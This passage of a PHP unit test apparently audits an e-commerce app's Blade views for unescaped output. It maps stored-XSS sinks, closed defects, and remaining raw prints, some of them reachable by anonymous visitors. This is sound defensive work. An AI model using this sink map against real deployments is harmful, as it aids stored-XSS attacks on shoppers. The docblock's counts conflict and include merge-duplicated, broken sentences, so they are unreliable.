<?php

namespace Tests\Unit\Security;

use Tests\Support\Security\UnescapedOutputCensus as Census;
use Tests\Support\StripsSourceComments;
use Tests\TestCase;

/**
 * `GAP-370` / `J43` -- THE CENSUS THE OWNER MADE A PRECONDITION OF REMOVING THE `xss` STRIP.
 * =================================================================================================
 *
 * THE DECISION THIS SERVES, verbatim: *"J43 -- Replace the strip with escaping on output. Stop
 * mutating stored data: let the input through intact and rely on escaping at the point of display.
 * Do it behind a census proving every affected surface escapes on output before removing the
 * strip."*
 *
 * So this file answers one question -- **does every surface that renders panel-written input escape
 * it?** -- and the answer is **NO**. `test_the_surfaces_that_render_input_without_escaping_are_the_
 * known_set` names the ones that do not, and while that set is non-empty the strip stays:
 * `App\Http\Middleware\XSS` is unchanged by the commit that adds this file, deliberately.
 *
 * HOW THE CLASSIFICATION WORKS, and why it is this way round.
 * -------------------------------------------------------------------------------------------------
 * `Census::safeShapes()` whitelists the expression shapes that are safe BECAUSE OF WHAT THEY ARE --
 * `Form::`/`Html::` (konekt/html, every value through `e()`), `e()`, `RichText::clean()`, a
 * translated literal, a paginator render. Everything else is unsafe BY DEFAULT and has to be named
 * in `INVENTORY` below with one of eleven dispositions. That is CLAUDE.md §3's rule -- enumerate the
 * SAFE set, because a list of dangerous spellings is always short by the one nobody thought of --
 * and it is why `{!! $review->description !!}` could not hide behind "it looks like the others".
 *
 * SUPERSEDED READING, kept per this file's convention and marked because two sentences that both
 * look current is how a reader picks the wrong one: *"1,979 of the 2,356 raw-print sites are safe
 * by shape. 377 are named here, out of 1,399 Blade files of which 500 hold a raw print at all."*
 * Every figure in it has moved; the measured ones are in the sentence below, and the integer
 * assertions in `test_the_totals_this_file_states_are_the_measured_ones` are the oracle for each.
 *
 * SUPERSEDED READING, marked for the same reason as the one above it: *"2,003 of the 2,380
 * raw-print sites are safe by shape. 377 are named here, out of 1,411 Blade files of which 503 hold
 * a raw print at all."* Three of its five figures moved on 2026-12-06; `377` did not, and neither
 * did the `Form::`/`Html::` figure below.
 *
 * SUPERSEDED READING [pre p-f-storefront]: *"2,005 of the 2,385 raw-print sites are safe by shape.
 * 380 are named here, out of 1,450 Blade files of which 508 hold a raw print at all."* Lane
 * `p-f-storefront` moved four of the five on 2026-12-06 at integration; `380` (unsafe) did not.
 *
 * SUPERSEDED READING [pre p-k-premium]: *"2,006 of the 2,386 raw-print sites are safe by shape.
 * 380 are named here, out of 1,452 Blade files of which 509 hold a raw print at all."* Lane
 * `p-k-premium` deleted two dead coupon views (`GAP-523`), moving four of the five; `380` (unsafe)
 * did not.
 *
 * SUPERSEDED READING [pre P03-A-03 third half]: *"1,996 of the 2,381 raw-print sites are safe by
 * shape. 385 are named here, out of 1,456 Blade files of which 508 hold a raw print at all."* Lane
 * D wrapped the three themes' home-page icons, logos and avatars in `<picture>` (GAP-274), adding
 * SIX `storefront_webp_source()` sites, all `E`; `sites` and `unsafe` moved by six, safe-by-shape,
 * `scannableFiles` and `bladeFiles` did not move at all. A SEVENTH followed the same day -- the
 * customer's own order list, the sixth `h-20 w-20` thumbnail -- so the pre-order-list reading was
 * *"1,996 of the 2,387 ... 391 are named here"* and only `sites` and `unsafe` moved again.
 *
 * AN EIGHTH SLICE OF THE SAME FEATURE FOLLOWED ON 2026-12-15 -- GAP-274's viewport-fraction half,
 * five wraps across the collection page's two grids and the three themes' blog cards. `E` again,
 * safe by shape HELD at 1,996 for the fourth consecutive slice, and `scannableFiles` moved by one
 * against five new sites because only `collection-list.blade.php` is new to that set. So the
 * pre-viewport reading was *"1,996 of the 2,388 ... 392 are named here"* out of 508 files.
 *
 * SUPERSEDED READING [pre ANA-003 (c)]: *"1,996 of the 2,393 raw-print sites are safe by shape.
 * 397 are named here, out of 1,456 Blade files of which 509 hold a raw print at all."* **AND THAT
 * SENTENCE'S BLADE TOTAL WAS ALREADY WRONG WHEN IT WAS WRITTEN** -- the measurement below it says
 * 1,462 and the integration note further down this docblock says 1,462 too, so the assertion that
 * the docblock quotes every measured figure was satisfied by the OTHER copy while the sentence a
 * reader actually reads carried 1,456. Corrected here rather than left, because this is the
 * sentence the owner-facing report quotes.
 *
 * ANA-003 (c) then took NINE raw prints OUT on 2026-12-15, which is the first fall here that is
 * not a deletion: `reports/{low,out,most}_stock_status.blade.php` each held FOUR
 * `DsBadge::render()` calls, one per verdict arm, in three BYTE-IDENTICAL bodies, and the arms
 * moved into `StockLevelWords::describe()` so each view renders ONE. All nine were safe by shape
 * and the survivors are the same shape, so `unsafe` HELD at 397 and safe-by-shape fell by exactly
 * nine. `scannableFiles` did not move: all three files still hold a raw print.
 *
 * SUPERSEDED READING [pre PRICE-003]: *"1,987 of the 2,384 raw-print sites are safe by shape. 397
 * are named here, out of 1,464 Blade files of which 509 hold a raw print at all."*
 *
 * **2026-12-16 — `PRICE-003`'s PRICED PERSONALISATION: ONE new site, safe by shape, and the other
 * four figures measured rather than assumed.** The site is
 * `Form::label('surcharge', __('Charge for this customisation'), ['class' => 'ss-label'])` in
 * `resources/views/product_customisation/index.blade.php` — the create form's new charge field,
 * written in the same shape as the four `Form::label` siblings immediately above it, so
 * `Census::safeReason()` answers *"laravelcollective/html: values and attributes through e()"* for
 * it exactly as for them. `unsafe` therefore HELD at 397 and the whole disposition distribution
 * with it. The slice also added a per-row inline EDIT form to the same view and a charge to the
 * shopper's personalisation form, and NEITHER contributed a site: every value in both goes through
 * `{{ }}`. `bladeFiles` (1,464) and `scannableFiles` (509) did not move because no view is new and
 * `product_customisation/index` already held a raw print. All six figures were read off
 * `Census::sites()`, `unsafeByShape()`, `bladeFiles()` and `scannableFiles()` on this tree before
 * this paragraph was written, which is the step the note further down records being skipped.
 *
 * SUPERSEDED READING [pre P06-06 slice 4]: *"1,988 of the 2,385 raw-print sites are safe by shape.
 * 397 are named here, out of 1,464 Blade files of which 509 hold a raw print at all."*
 *
 * **2026-12-16 — `P06-06` SLICE 4, THE PREMIUM OPERATOR REGISTERS: ONE new view, ZERO new sites,
 * and this is the shape where a reader expects the opposite.** The view is
 * `resources/views/layouts/includes/store-syria-premium-operator.blade.php`, the include that links
 * the slice's new stylesheet — the sibling of `layouts/includes/store-syria-ds.blade.php`. It was
 * READ rather than inferred from the completeness limb being green: its whole body is one `<link>`
 * whose two values go through `{{ asset(...) }}` and
 * `{{ \App\Support\Ui\DesignSystemAssets::version(...) }}`, and it holds no `{!!`, no `{{{` and no
 * `<script>` at all. So `bladeFiles` is the ONLY figure that moves, 1,464 -> 1,465, and
 * `scannableFiles` 509, `sites` 2,385, `unsafe` 397 and safe-by-shape 1,988 all stand, each
 * re-measured by the assertions below rather than assumed. **A SECOND INCLUDE OF THE SAME SHAPE
 * ARRIVED AT INTEGRATION ON THE SAME DAY** — `layouts/includes/store-syria-premium.blade.php`,
 * lane premium-merchant's opt-in sheet — so `bladeFiles` is **1,466**, and the other five were
 * re-measured on the merged tree and every one holds. Each lane had measured its own worktree
 * correctly; neither could see the other's file. THE SLICE ALSO REWROTE THREE OPERATOR
 * VIEWS END TO END — `superadmin/host_claims`, `superadmin/security_log` and
 * `superadmin/platform_incidents/index`, about 400 changed lines between them — and not one of the
 * three is new and not one gained a raw print, which is the half of a diff this size a reader
 * expects to move here and which does not.
 *
 * **1,988 of the 2,385 raw-print sites are safe by shape. 397 are named here**, out of 1,467 Blade
 * files of which 509 hold a raw print at all.
 *
 * **2026-12-18 — THE `P06-06` OPERATOR-ACCESS RECOMPOSE ADDED ONE PARTIAL, 1,466 -> 1,467.** The
 * recompose of `iam/operator-access.blade.php` extracted the per-account card into a new include,
 * `resources/views/iam/partials/operator-access-card.blade.php`, so the register's two section
 * loops write the markup once. IT HOLDS ZERO RAW PRINTS — READ, not inferred: every value goes
 * through `{{ }}`, and it holds no `{!!`, no `{{{`, no `<?=` and no `<script>`. So `scannableFiles`
 * 509, `sites` 2,385, `unsafe` 397 and safe-by-shape 1,988 all stand — each re-measured by the
 * assertions below — and only this count moves. WHY IT WENT RED TWO SLICES LATER: the
 * operator-access recompose ran `tests/Unit/Ui`, `Localisation` and the composition census, not
 * `tests/Unit/Security`, so the new partial reached the branch without this census seeing it — the
 * same out-of-slice shape CLAUDE.md §3 records for `tests/Feature/Tenancy`. The operator-staff
 * recompose of the same day rewrote an EXISTING view end to end and added no file, so it is not the
 * cause and contributes nothing here.
 *
 * **2026-12-15 — `PRICE-002`'s MARKETS AXIS: the Blade total is 1,464 and NOTHING ELSE MOVED.** Two
 * new views, `resources/views/store_markets/index.blade.php` and
 * `resources/views/front_end/partials/market-switcher.blade.php`. Both were READ rather than
 * inferred from the completeness limb: every value in each goes through `{{ }}`, neither holds a
 * `{!!` or a `{{{`, and the switcher's inline `<script>` interpolates no markup (it calls
 * `form.submit()` on a change event). So `scannableFiles` 509, `sites` 2,384, `unsafe` 397 and
 * safe-by-shape 1,987 all stand, each re-measured by the assertions below rather than assumed. (1,414, then 1,417, then 1,425, then 1,426, then
 * **1,996 of the 2,376 raw-print sites are safe by shape. 380 are named here**, out of 1,458 Blade
 * files of which 507 hold a raw print at all. (1,414, then 1,417, then 1,425, then 1,426, then
 * 1,429, then 1,430, then 1,433, then 1,434, then 1,437, then 1,439 when lane `p-c-fulfil` added the
 * RET-002 and INV-008 queue views during the 2026-12-06 integration, which took TEN merges to settle,
 * then 1,447 when lane `p-a-bundles` added the eight bundle/personalisation/collection/favourite
 * views -- and that lane, unlike the four before it, DID move three other figures with it:
 * `scannableFiles` 505 -> 508, `sites` 2,382 -> 2,385 and `unsafe` 377 -> 380 (three `V` sites in the
 * inventory), while safe-by-shape and the `Form::`/`Html::` figure held, every figure MEASURED on the
 * merged tree rather than summed, then 1,448 when lane `p-d-money` added the cash-on-delivery
 * reconciliation view `resources/views/order/cod-reconciliation.blade.php`, which holds ZERO raw
 * prints -- every figure, number and label goes through `{{ }}` -- and so moved no other figure,
 * then 1,450 when lane `p-b-inv003` added the two stocktake views, then 1,452 when lane
 * `p-f-storefront` added `platform/docs/_video.blade.php` and `setting/review_setting.blade.php`
 * (both ZERO raw prints) AND moved three other figures through ONE modified view:
 * `platform/layout.blade.php` gained the JSON-LD block `PlatformSiteStructuredData::forCurrentRequest()`
 * at :128, safe by shape, so `scannableFiles` 508 -> 509, `sites` 2,385 -> 2,386 and safe-by-shape
 * 2,005 -> 2,006 while `unsafe` HELD at 380, then 1,450 when lane `p-k-premium` DELETED the two dead
 * coupon views `order/create.blade.php` and `order/edit.blade.php` (`GAP-523`): minus two Blade
 * files and minus ten safe-by-shape `Form::`/`Html::` sites, so `scannableFiles` 509 -> 507, `sites`
 * 2,386 -> 2,376 and safe-by-shape 2,006 -> 1,996 while `unsafe` HELD at 380, then 1,454 when lane
 * `p-h-saas` added four views (`iam/operator-access`, `subscription/index`, `subscription/invoice`,
 * `superadmin/decisions`), ALL holding zero raw prints, so `scannableFiles` 507, `sites` 2,376,
 * safe-by-shape 1,996 and `unsafe` 380 all stand still -- only `bladeFiles` moves -- every figure
 * MEASURED on the merged tree, not summed, then 1,455 when the Laravel-12 consolidation added
 * `resources/views/price_lists/index.blade.php` (PRICE-002 / GAP-186, the merchant price-list
 * screen), which holds ZERO raw prints -- every value goes through `{{ }}` -- so again `scannableFiles`
 * 507, `sites` 2,376, safe-by-shape 1,996 and `unsafe` 380 all stand still and only `bladeFiles` moves,
 * then 1,456 when lane D added `resources/views/front_end/partials/price-breakdown.blade.php`
 * (PRICE-006, the shopper-facing price explanation shared by the product page, the cart and the
 * checkout), which holds ZERO raw prints -- every label, note and amount goes through `{{ }}`, the
 * amounts through `currency_format_with_sym()` inside `<bdi>` -- so `scannableFiles` 507, `sites`
 * 2,376, safe-by-shape 1,996 and `unsafe` 380 all stand still once more. THAT ONE WENT UNCOUNTED
 * FOR A DAY, which is the same shape as the marketing lane's eight below: the view landed on
 * 2026-12-13 in a slice whose own targeted run did not include this census, and it was found by the
 * NEXT slice in the same lane running it. A census in no per-merge set is a census nobody runs.
 * then 1,458 when lane `j-support` added THREE first-party views across two commits: the scoped support
 * read console `superadmin/support_access_console.blade.php` and its `_slice` partial (`SUPPORT-004`'s
 * fourth clause, `GAP-197`) and the merchant verification entry point
 * `components/ss/verification-link.blade.php` (`GAP-379`). All three hold ZERO raw prints -- every value
 * goes through `{{ }}` or `__()`, there is no `{!!` and no `{{{` in any of them -- so `scannableFiles`
 * 507, `sites` 2,376, safe-by-shape 1,996 and `unsafe` 380 all stand still and only `bladeFiles` moves.
 * **AND THAT LANE WAS THE INTEGRATOR NOTE BELOW HAPPENING AGAIN, INSIDE A LANE RATHER THAN AT A MERGE:**
 * this census was in none of its per-slice test sets, so the two commits that added the views both read
 * green and the red surfaced only when a later slice ran a wider set by chance. A census nobody's slice
 * set names is a census that reports at integration, whoever added the file.
 * **INTEGRATION 2026-12-13 — THE TWO READINGS ABOVE ARE BOTH CORRECT AND NEITHER TOTAL IS.**
 * Lane D's one view and lane `j-support`'s three both exist on this tree, and so do views from
 * other lanes that neither note knew about, so the Blade total is **1,462** — measured, not
 * summed. The integrator wrote 1,459 here first (1,455 + 1 + 3) and this file's own assertion
 * refused it, which is the message that assertion carries: re-measure, never add up the notes.
 * `scannableFiles` 508, `sites` 2,387, `unsafe` 391 and safe-by-shape 1,996 did not move.
 *
 * The integrator notes
 * beside the `bladeFiles` assertion record why a branch's own total is not the merged one, and the
 * one beside the marketing lane's eight views records the day those eight went uncounted because
 * this census was in no per-merge set.
 *
 * FOUR STALE COPIES OF THIS VERY SENTENCE WERE DELETED FROM THIS DOCBLOCK ON 2026-12-06, and the
 * reason is a correction to how these merges are being resolved. Each arriving branch carries its
 * own copy of this paragraph with its own total, and the resolver that merges this file keeps BOTH
 * sides' prose -- which is the right default for an ARGUMENT, because a branch's reasoning about
 * its own change is not replaceable, and the wrong one for a RESTATED FIGURE: ten merges had left
 * sentences reading 1,412, 1,414, 1,417 and 1,418 standing beside the live one, every one of them
 * false and none of them asserted, because `assertStringContainsString` is satisfied by the live
 * copy and says nothing about its neighbours. A figure's history belongs in the parenthesis above,
 * where it is explicitly historical; a second declarative sentence stating an old total is the
 * duplicated-figure hazard this census was built to measure, growing inside the census.) That is the same order as the two earlier partial
 * censuses recorded in `docs/security/P01-SECURITY-WORK-QUEUE.md` -- P1-SEC-75 §f counted the `{!!`
 * lines, and P1-SEC-80 read *"the 405 lines left after the plainly server-made shapes were
 * dropped"*. This one differs from both in being executable, in covering all three rendered view
 * trees and the `<?=` spelling, and in carrying a disposition per site.
 *
 * WHAT A DISPOSITION IS NOT. It is a statement about WHAT the site prints, reached by reading the
 * value's writer and the pins that already exist. It is not a proof that the site is unexploitable:
 * `DISPOSITIONS` marks four of the eleven as *rendering input without escaping it*, and those are
 * the finding, not the exception list.
 *
 * FOUR DEFECTS THIS CENSUS FOUND, none previously recorded. All four are CLOSED, in the commit
 * after the one that added this file, each with its own failing test first
 * (`tests/Feature/Security/StorefrontFreeTextEscapingTest`) -- so disposition `X` is now empty, the
 * three views have left the inventory altogether, and `variantlist`'s eight sites stay in it as `E`
 * because they still print markup, now escaped where it is built:
 *
 *   1. `themes/stylique/views/main_file.blade.php` printed `$review->description` raw and
 *   2. `themes/techzonix/views/main_file.blade.php` printed the same column raw -- a **shopper's**
 *      review text, written through `POST api/{slug}/add-review` (`ApiController::add_review()`),
 *      on the storefront HOME page of every visitor. `themes/greentic` prints the identical value
 *      with `{{ }}`, which is both the evidence that it was an accident and the fix.
 *      `config('theme.active')` is `stylique`, so a store with an empty `theme_id` rendered the
 *      affected copy.
 *   3. `resources/views/front_end/pages/faq.blade.php` printed `$detail->answer` raw while printing
 *      `$detail->question` with `{{ }}` nine lines above it. The editor behind both is
 *      `Form::textarea` -- a plain field, not a rich-text one.
 *   4. `App\Models\ProductVariant::variantlist()` concatenated a `ProductAttribute::name` and a
 *      variant value into HTML with no escaping, and eight views print the result raw: the cart, the
 *      cart sidebar, the checkout, the order detail, the order-list filter and the refund page,
 *      plus two vendored `SkipCart` views. The attribute name is merchant- or staff-written through
 *      the panel; the readers are shoppers.
 *
 * WHAT IS LEFT, AND IT IS NOT AN ESCAPING BUG. The 141 sites that still render typed input without
 * escaping it are three design decisions rather than accidents: `R` is the rich-text feature (a
 * product description, a page's content, a blog post, an e-mail template), `C` is code the merchant
 * or operator supplies on purpose (custom CSS and JS, a pixel snippet, a chat widget), and `M` is a
 * vendored module's own sink. So *"every affected surface escapes on output"* cannot become true by
 * fixing views: it needs an owner disposition on those three classes, which is what the J43 report
 * asks for. Until then the strip stays.
 *
 * THAT FIGURE WAS 144 UNTIL 2026-11-30, AND THE TWO THAT LEFT ARE WHY `M` NEEDED READING RATHER THAN
 * COUNTING. `docs/security/J43-DISPOSITION-M-CORRECTION.md` had already shown that `M`'s stated
 * reason ("renders only when the module is activated") was false, and it said in as many words that
 * the 16 non-`LandingPage` `M` sites were NOT measured. Measuring them
 * (`docs/security/J43-DISPOSITION-M-CONTAINMENT.md`,
 * `tests/Feature/Security/VendoredModuleRawPrintContainmentTest`) found fourteen contained -- by a
 * host override view, by the absence of a column, by being an outgoing mail body, by a panel session
 * plus an ownership rule, or by an operator-only writer -- and **two with no containment at all**,
 * both the one-view-printing-raw-what-its-siblings-escape shape this census had already found three times. Both are now
 * escaped where the value is built, both carry `E`, and NEITHER fix edits `packages/workdo/`.
 */
final class UnescapedOutputCensusTest extends TestCase
{
    use StripsSourceComments;

    /**
     * The eleven dispositions. `rendersInput` is the J43 question: does this site put a value
     * somebody typed into a page without escaping it?
     *
     * @var array<string, array{0: string, 1: bool}> code => [what it means, rendersInput]
     */
    private const DISPOSITIONS = [
        'V' => ['a rendered Blade view, or a helper that returns one -- its own prints are sites in this census. Product::actionLinks/getProductPrice/ProductcardButton/productSalesPage/Manage*Price render front_end/hooks/*; getMenu/getSideMenu go through generateMenu(), which renders partision/menu-{tree,zones}', false],
        'E' => ['escaped where the value is built, with a named pin: buildCategoryTree (CategoryTreeEscapingTest), metaKeywordSetting (MetaKeywordSettingEscapingTest), PosController (PanelFragmentStoredXssTest), currency_format_with_sym (CurrencySymbolTest), variantlist (StorefrontFreeTextEscapingTest), SanitisedBarcode and MarketingCardStoreText (VendoredModuleRawPrintContainmentTest -- both reach a VENDORED view without editing it), DocumentationRenderer::html, nl2br(e())', false],
        'S' => ['a value the server makes -- a number, a date, an id, a route, a locale, or markup this view builds from one', false],
        'L' => ['a library\'s own markup from a server-made argument: NoCaptcha, QrCode::generate, a barcode of an order id, the 2FA QR', false],
        'J' => ['json_encode() into a <script> block. PHP escapes the solidus by default, so a value cannot close the block', false],
        'F' => ['a flashed session message. CLASSIFIED FROM THE SINK, which is the weakest disposition here: the flashes these print are application sentences and validator messages, and a controller that flashed request text or an exception message into one would be a finding this census cannot see. P1-SEC-75 INT-2 is the known instance -- a module layout printing a flash inside a single-quoted JS string, where an apostrophe breaks out -- and it is recorded there as latent, not closed', false],
        'T' => ['a theme setting: raw on output, but REFUSED at the writer by ThemeSettingValidator (ThemeConfigurationService::writeSettings). The control is the writer, not the strip', false],
        'R' => ['RICH TEXT BY DESIGN -- a field the product edits as HTML and renders as HTML. The owner decision is P1-SEC-80 C-5, beside storecss/storejs', true],
        'C' => ['CODE the merchant or operator supplies on purpose: custom CSS, custom JS, a pixel snippet, a chat widget', true],
        'M' => ['a VENDORED module sink in packages/workdo/, printing typed text. Not editable here; a host-side override (resources/views/vendor/<namespace>/...) is the only route. CONTAINMENT IS PER SITE AND IS NOT "the module is activated": loadDynamicAddons() has no is_enable predicate, so a disabled module still registers its views, and LandingPage and LynomiaChat are in PackageServiceProvider::register()\'s $staticAddons and resolve with add_on_managers empty. 49 of these 63 sites are LandingPage\'s and render for an ANONYMOUS visitor on GET /, GET pricing, GET add-on and GET add-on/details/{slug}. See docs/security/J43-DISPOSITION-M-CORRECTION.md, and docs/security/J43-DISPOSITION-M-CONTAINMENT.md for the per-site statement of the other 14 (the two that had NO containment left M for E on 2026-11-30 -- see NOTES)', true],
        'X' => ['AN OPEN DEFECT: first-party, plain-text input, no design reason. The four this census found are closed; the code stays defined because it is what the next one gets', true],
    ];

    /** A sentence for the entries that need one beyond their disposition. */
    private const NOTES = [
        'resources/views/front_end/pages/product-list.blade.php :: $ssGridHtml ?? \'\''
            => '`CUST-003`. The catalogue GRID, rendered by `HomeController::product_page_filter()` -- the same handler the page\'s script fetches it from -- and handed in by `HomeController::product_page()`; before that this method passed no products at all and the grid needed JavaScript to appear. `V` for the same reason the price helpers are: the markup is `front_end/pages/product_list_filter.blade.php` rendered through `x-product-card`, and those views\' own prints are sites in this census. `product_page()` substitutes `\'\'` for anything that is not a string, so no request byte reaches this print that the fragment did not already escape. ShopperCatalogueSearchWithoutJavascriptTest',
        'resources/views/front_end/pages/wishlist.blade.php :: $ssFavouritesHtml ?? \'\''
            => '`CUST-005`. The favourites TABLE, rendered by `WishlistController::wishlist()` -- the same handler the script fetches it from -- and handed in by `HomeController::wishlist()`; before that this container was empty and a shopper with scripting off saw no list at all. `V` for the same reason the price helpers are `V`: the markup is a rendered Blade view, and that view is `front_end/common/wish_list.blade.php`, whose own prints are sites in this census (it holds none, measured). The only thing this print can contain is that view\'s output or the empty string -- `HomeController::wishlist()` substitutes `\'\'` for anything that is not a string -- so no request byte reaches it that the fragment did not already escape. ShopperFavouritesWithoutJavascriptTest',
        'resources/views/front_end/pages/cart-list.blade.php :: \\App\\Models\\ProductVariant::variantlist($product->variant_id)'
            => 'one of the eight sites that print variantlist(). `E` because the helper now escapes the attribute name and the variant value -- the only fix that reaches the two vendored SkipCart views. StorefrontFreeTextEscapingTest',
        'packages/workdo/ProductBarCode/src/resources/views/pages/qrcode.blade.php :: DNS1D::getBarcodeHTML($code, $barcode_type, 1, 30, $barcode_color)'
            => 'the barcode VALUE and COLOUR are merchant-written, unlike the order-id barcodes classified L; P1-SEC-80 §h already records this module as printing a product name raw. **RE-DISPOSITIONED M -> E on 2026-11-30**, because the colour is now judged where the markup is BUILT: `App\Support\Html\SanitisedBarcode` is bound over the package\'s own `DNS1D` singleton and passes `$color` through `RichText::cssColor()`. Same reason the two vendored SkipCart views carry `E` -- the fix reaches a vendored view without editing it. Before it, a stored `barcode_color` reached an ANONYMOUS shopper\'s cart markup inside a `style` attribute, measured. VendoredModuleRawPrintContainmentTest; docs/security/J43-DISPOSITION-M-CONTAINMENT.md',
        'packages/workdo/Marketing/src/resources/views/card/theme2/index.blade.php :: $store->industry'
            => '**RE-DISPOSITIONED M -> E on 2026-11-30.** EIGHTEEN of the other twenty card themes print this column with `{{ }}` and the remaining two print it nowhere (measured per theme as an exact map; this entry first said "the other TWENTY") and its editor is `Form::text(\'sub_title\', ...)`, so the raw print is an accident of one file -- the same shape as the three this census already closed. `GET cards/{slug}` carries no authentication, and before the fix an anonymous visitor got the value verbatim (measured). `App\View\Composers\MarketingCardStoreText` escapes it where the view is composed; the composer, not an override view, because an override would be a 1,991-line verbatim copy that duplicates six unrelated raw prints into resources/views. VendoredModuleRawPrintContainmentTest; docs/security/J43-DISPOSITION-M-CONTAINMENT.md',
    ];

    /**
     * The 378 raw prints that are not safe by shape, each with its disposition.
     *
     * Keyed `path :: expression` and not by line number: an absolute line citation goes stale on
     * any insertion above it (CLAUDE.md §3), and a disposition is about WHAT is printed. Two
     * identical expressions in one file share one entry.
     *
     * @var array<string, string>
     */
    private const INVENTORY = [
        'packages/workdo/AuctionProduct/src/resources/views/auctionorder/shippinglabel.blade.php :: DNS1D::getBarcodeHTML($order[\'order_id\'], \'C128\')' => 'L',
        'packages/workdo/AuctionProduct/src/resources/views/index.blade.php :: $msg' => 'F',
        'packages/workdo/AuctionProduct/src/resources/views/pages/auction_product_detail.blade.php :: $product->description' => 'R',
        'packages/workdo/AuctionProduct/src/resources/views/pages/auction_slider.blade.php :: \\App\\Models\\Product::actionLinks($slug, $item)' => 'V',
        'packages/workdo/AuctionProduct/src/resources/views/pages/auction_slider.blade.php :: currency_format_with_sym($bid_amount)' => 'E',
        'packages/workdo/AutomaticOrderPrinting/src/resources/views/template/template1.blade.php :: DNS2D::getBarcodeHTML( route(\'shippinglabel.pdf\', [ \'id\' => $order[\'id\'] ?? 0, \'template\' => \'template1\', \'color\' => \'#fff\', ]), \'QRCODE\', 2, 2, )' => 'L',
        'packages/workdo/AutomaticOrderPrinting/src/resources/views/template/template10.blade.php :: DNS2D::getBarcodeHTML( route(\'shippinglabel.pdf\', [ \'id\' => $order[\'id\'] ?? 0 , \'template\' => \'template1\', \'color\' => \'#fff\', ]), \'QRCODE\', 2, 2, )' => 'L',
        'packages/workdo/AutomaticOrderPrinting/src/resources/views/template/template2.blade.php :: DNS2D::getBarcodeHTML( route(\'shippinglabel.pdf\', [ \'id\' => $order[\'id\'] ?? 0, \'template\' => \'template1\', \'color\' => \'#fff\', ]), \'QRCODE\', 2, 2, )' => 'L',
        'packages/workdo/AutomaticOrderPrinting/src/resources/views/template/template3.blade.php :: DNS2D::getBarcodeHTML( route(\'shippinglabel.pdf\', [ \'id\' => $order[\'id\'] ?? 0, \'template\' => \'template1\', \'color\' => \'#fff\', ]), \'QRCODE\', 2, 2, )' => 'L',
        'packages/workdo/AutomaticOrderPrinting/src/resources/views/template/template4.blade.php :: DNS2D::getBarcodeHTML( route(\'shippinglabel.pdf\', [ \'id\' => $order[\'id\'] ?? 0, \'template\' => \'template1\', \'color\' => \'#fff\', ]), \'QRCODE\', 2, 2, )' => 'L',
        'packages/workdo/AutomaticOrderPrinting/src/resources/views/template/template5.blade.php :: DNS2D::getBarcodeHTML( route(\'shippinglabel.pdf\', [ \'id\' => $order[\'id\'] ?? 0, \'template\' => \'template1\', \'color\' => \'#fff\', ]), \'QRCODE\', 2, 2, )' => 'L',
        'packages/workdo/AutomaticOrderPrinting/src/resources/views/template/template6.blade.php :: DNS2D::getBarcodeHTML( route(\'shippinglabel.pdf\', [ \'id\' => $order[\'id\'] ?? 0, \'template\' => \'template1\', \'color\' => \'#fff\', ]), \'QRCODE\', 2, 2, )' => 'L',
        'packages/workdo/AutomaticOrderPrinting/src/resources/views/template/template7.blade.php :: DNS2D::getBarcodeHTML( route(\'shippinglabel.pdf\', [ \'id\' => $order[\'id\'] ?? 0, \'template\' => \'template1\', \'color\' => \'#fff\', ]), \'QRCODE\', 2, 2, )' => 'L',
        'packages/workdo/AutomaticOrderPrinting/src/resources/views/template/template8.blade.php :: DNS2D::getBarcodeHTML( route(\'shippinglabel.pdf\', [ \'id\' => $order[\'id\'] ?? 0, \'template\' => \'template1\', \'color\' => \'#fff\', ]), \'QRCODE\', 2, 2, )' => 'L',
        'packages/workdo/AutomaticOrderPrinting/src/resources/views/template/template9.blade.php :: DNS2D::getBarcodeHTML( route(\'shippinglabel.pdf\', [ \'id\' => $order[\'id\'] ?? 0, \'template\' => \'template1\', \'color\' => \'#fff\', ]), \'QRCODE\', 2, 2, )' => 'L',
        'packages/workdo/BoostSales/src/resources/views/pages/boostSalesModelPopup.blade.php :: \\App\\Models\\Product::getProductPrice($item, $store ?? null)' => 'V',
        'packages/workdo/Campaigns/src/resources/views/analytics.blade.php :: json_encode($devicearray)' => 'J',
        'packages/workdo/Campaigns/src/resources/views/superAdmin/campaigns.blade.php :: $settings[\'product_campaign_description\']' => 'M',
        'packages/workdo/Campaigns/src/resources/views/superAdmin/campaigns.blade.php :: $settings[\'product_campaign_heading\']' => 'M',
        'packages/workdo/DigitalProduct/src/resources/views/index.blade.php :: $msg' => 'F',
        'packages/workdo/EMailBox/src/resources/views/mail/create.blade.php :: $message->getHTMLBody(true)' => 'M',
        'packages/workdo/EMailBox/src/resources/views/mail/email_template.blade.php :: $content' => 'M',
        'packages/workdo/EMailBox/src/resources/views/mail/reply.blade.php :: $message->getHTMLBody(true)' => 'M',
        'packages/workdo/EMailBox/src/resources/views/mail/show.blade.php :: $message->getHTMLBody(true)' => 'M',
        'packages/workdo/GoogleAuthentication/src/resources/views/setting/tab_form.blade.php :: $data[\'google2fa_url\']' => 'L',
        'packages/workdo/Helpdesk/src/resources/views/helpdesk_ticket/master.blade.php :: $message' => 'F',
        'packages/workdo/Helpdesk/src/resources/views/helpdesk_ticket/show.blade.php :: $conversion->description' => 'M',
        'packages/workdo/Helpdesk/src/resources/views/helpdesk_ticket/show.blade.php :: $ticket->description' => 'M',
        'packages/workdo/Helpdesk/src/resources/views/helpdesk_ticket/ticket_reply.blade.php :: $conversion->description' => 'M',
        'packages/workdo/Helpdesk/src/resources/views/helpdesk_ticket/ticket_reply.blade.php :: $ticket->description' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/landingpage/qr_code/QR.blade.php :: json_encode(url(\'/\'))' => 'J',
        'packages/workdo/LandingPage/src/Resources/views/layouts/custompage.blade.php :: $page[\'menubar_page_contant\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/custompage.blade.php :: $page[\'menubar_page_name\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/custompage.blade.php :: $setting[\'color\'] ?? \'linear-gradient(141.55deg, rgba(240, 244, 243, 0) 3.46%, #ffffff 99.86%)\'' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/custompage.blade.php :: $settings[\'joinus_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/custompage.blade.php :: $settings[\'joinus_heading\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/custompage.blade.php :: $settings[\'site_description\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/custompage.blade.php :: $settings[\'topbar_notification_msg\']' => 'M',
        'packages/workdo/LandingPage/src/Resources/views/layouts/custompage.blade.php :: $testimonial->testimonials_description' => 'M',
